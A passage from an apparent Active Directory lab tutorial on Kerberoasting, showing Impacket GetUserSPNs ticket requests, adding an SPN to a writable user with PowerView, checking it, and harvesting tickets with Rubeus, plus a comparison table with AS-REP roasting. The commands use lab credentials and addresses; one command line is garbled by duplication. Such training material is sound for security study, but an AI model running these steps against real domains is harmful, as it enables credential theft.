GetUserSPNs.py whoami.local/user1:'Password1234' -dc-ip 172.16.0.100 -request
```
{% endcode %}

This command:

* authenticates to the domain;
* lists accounts with SPN;
* requests TGS tickets;
* displays the retrieved hashes.

---

## Kerberoasting via SPN Modification <a href="#kerberoasting-via-spn-modification" id="kerberoasting-via-spn-modification"></a>

### Principle <a href="#kerberoasting-via-spn-modification-principle" id="kerberoasting-via-spn-modification-principle"></a>

If you have write rights on a user, for example:

```
GenericWriteGenericAllWriteProperty
```

we can add an SPN to it.

Once the SPN is added, this account becomes kerberoastable.

### Example with `evy.marnia` <a href="#kerberoasting-via-spn-modification-example-with-evymarnia" id="kerberoasting-via-spn-modification-example-with-evymarnia"></a>

In your lab, we imagine that `user1` has write permission on:

```bash
evy.marnia
```

We add an SPN:

{% code overflow="wrap" %}
```bash
Set-DomainObject -Identity evy.marnia -Set @{serviceprincipalname='test/testing'}
```
{% endcode %}

### Check the creation of the SPN <a href="#kerberoasting-via-spn-modification-check-the-creation-of-the-spn" id="kerberoasting-via-spn-modification-check-the-creation-of-the-spn"></a>

{% code overflow="wrap" %}
```powershell
Get-NetUser -SPN Get-NetUser -SPN | select serviceprincipalname
```
{% endcode %}

We should see the SPN added:

<figure><img src="../../.gitbook/assets/image (3286).png" alt=""><figcaption></figcaption></figure>

### Collect the ticket with Rubeus <a href="#kerberoasting-via-spn-modification-collect-the-ticket-with-rubeus" id="kerberoasting-via-spn-modification-collect-the-ticket-with-rubeus"></a>

{% code overflow="wrap" %}
```bash
.\Rubeus.exe kerberoast
```
{% endcode %}

### Retrieve the ticket with Impacket <a href="#kerberoasting-via-spn-modification-retrieve-the-ticket-with-impacket" id="kerberoasting-via-spn-modification-retrieve-the-ticket-with-impacket"></a>

```bash
GetUserSPNs.py whoami.local/user1:'Password1234' -dc-ip 172.16.0.100 -request
```

<figure><img src="../../.gitbook/assets/{6119E82D-86EA-4E4A-8802-F708731F4AD6}.png" alt=""><figcaption></figcaption></figure>

---

## Difference between AS-REP Roasting and Kerberoasting <a href="#difference-between-as-rep-roasting-and-kerberoasting" id="difference-between-as-rep-roasting-and-kerberoasting"></a>

| Technical       | Target                         | Condition                  | Authentication required | Data retrieved       |
| --------------- | ------------------------------ | -------------------------- | ----------------------- | -------------------- |
| AS-REP Roasting | Users without Kerberos preauth | `DONT_REQ_PREAUTH` enabled | No, in some cases       | Encrypted AS-REP     |
| Kerberoasting   | Accounts with SPN              | Service account with SPN   | Yes, generally          | Encrypted TGS ticket |
